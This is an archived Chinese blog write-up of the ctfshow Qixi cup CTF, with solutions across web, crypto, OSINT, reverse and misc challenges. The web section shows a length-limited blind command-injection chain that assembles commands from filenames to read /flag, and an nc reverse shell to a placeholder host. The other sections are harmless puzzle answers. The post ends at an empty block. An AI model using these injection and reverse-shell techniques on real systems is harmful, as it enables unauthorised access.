---
title: ctfshow七夕杯WP
author: shenghuo2
blog_name: shenghuo2's Blog
blog_url: https://blog.shenghuo2.top/
source_url: https://blog.shenghuo2.top/posts/158
published_at: '2022-08-06'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- Hugo
- FixIt
- Writeup
summary: ctfshow七夕杯WP 这次比赛在最后掉出了前十 错过了奖品 挺可惜的 下次再接再厉 web web签到限制长度无回显命令执行 https://xz.aliyun.com/t/2748#toc-4 我弹了半天shell发现弹不出来
  然后构造的不出网命令执行 ls echo "Lw=="|base64 -d>1.php...
license: 版权归原作者所有
content_hash: sha256:c64366a4864ad32f7e009cf0f641d8a4a63ec82fe9e2e50c146f3aee52dcabf1
---

> **原文标题**：ctfshow七夕杯WP
> **作者 / 博客**：shenghuo2（[shenghuo2's Blog](https://blog.shenghuo2.top/)）
> **原文链接**：<https://blog.shenghuo2.top/posts/158>
> **发布日期**：2022-08-06 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

警告

本文最后更新于 2023-02-01，文中内容可能已过时。

> 这次比赛在最后掉出了前十 错过了奖品
>
> 挺可惜的 下次再接再厉

## web

### web签到

限制长度无回显命令执行

<https://xz.aliyun.com/t/2748#toc-4>

我弹了半天shell发现弹不出来

然后构造的不出网命令执行

> ls `echo "Lw=="|base64 -d`>1.php

```
>php
>1.\\
>\>\\
>-d\`\\
>\ \\
>64\\
>base\\
>\"\|\\
>Lw==\\
>\ \"\\
>echo\\
>\ \`\\
>ls\\
ls -t>_
sh _
```

```gdscript3
bin dev etc flag home lib media mnt opt proc root run sbin srv sys tmp usr var
```

> head `echo "L2ZsYWc="|base64 -d`>1.php

```
>php
>1.\\
>\>\\
>-d\`\\
>\ \\
>64\\
>base\\
>\"\|\\
>YWc=\\
>L2Zs\\
>\ \"\\
>echo\\
>\ \`\\
>head\\
ls -t>_
sh _
```

### easy_cmd

nc主动弹shell

```
nc xxx.xxx.xxx.xxx port -e /bin/sh
```

[![image-20220806002133314](./images/01.png)](https://file.shenghuo2.top/typecho/202208060021354.png?size=large)

```
ctfshow{2da5bf48-12af-49d6-85f4-aea75df35b24}
```

## CRYPTO

### 密码签到

> 大牛在今年的hvv过程中，渗透进某业务系统，发现了密文,可是不知道如何解出明文，你能帮他找出来吗？
>
> 已知密文由两部分组成，后面的推测为秘钥
>
> 密文如下：
>
> y3rmc2hvd3tjcnlwdg9fc2lnbmlux2lzx2vhc3l9-a0004008a0

应该是base64大小写爆破

我没有脚本 直接解base64然后猜的

[![image-20220805231907876](./images/02.webp)](https://file.shenghuo2.top/typecho/202208052319976.png?size=large)

```
ctfshow{crypto_signin_is_easy}
```

## osint

### 社工签到

> 大牛梦寐以求的地方，你能找到照片所属小镇名字吗？
>
> 格式ctfshow{小镇名字}
>
> 例如ctfshow{童话小镇}

直接百度搜图可以搜到一篇旅游文章

可以知道为天涯镇

```
格式ctfshow{小镇名字}
```

```
ctfshow{天涯小镇}
```

### 迷失的大象

> 感谢@大菜鸡供题
>
> 图中是去年一路北上的大象，出发时有17头，但是中途一对大象喝醉，被遣返回原籍，剩15头了，你能找到那对象回哪里去了吗？
>
> flag格式ctfshow{**原籍县区全称**}

<https://travel.sohu.com/a/559674305_121390700>

可以知道是普洱墨江

搜索可知

```
ctfshow{墨江哈尼族自治县}
```

### 大飞机

> 请根据图中线索，找到飞机航班号,**字母大写**
>
> 格式ctfshow{航班号}
>
> 如：ctfshow{FK777}

Google搜索可得型号为波音747-8 百度识图知道公司为国航

搜索得到

[![image-20220804190628868](./images/03.webp)](https://file.shenghuo2.top/typecho/202208041906106.png?size=large)

```
ctfshow{CA981}
```

## re

### 逆向签到

010打开搜ctfshow能发现

[![image-20220806003313221](./images/04.webp)](https://file.shenghuo2.top/typecho/202208060033259.png?size=large)

```
ctfshow{Hºre_sign_H‰EÐH‰UØH¸is_easy_H‰EàfÇEè}
```

还是猜flag

```
ctfshow{re_sign_is_easy_}
```

## misc

### 杂项签到

flag在图片尾

[![image-20220805232042450](./images/05.webp)](https://file.shenghuo2.top/typecho/202208052320479.png?size=large)

```
ctfshow{misc_sign_is_easy}
```

### 你会lsb吗

下载下来发现文件的16进制是倒过来的

正序后解压得到一个`stego.png`

注意图片尾有一个`ctfshow`

[![image-20220805232244666](./images/06.webp)](https://file.shenghuo2.top/typecho/202208052322695.png?size=large)

结合lsb猜测为有密码的lsb隐写

用`cloacked-pixel`解

```
python lsb.py extract stego.png ctfshow
```

得到一串emoji

```

```
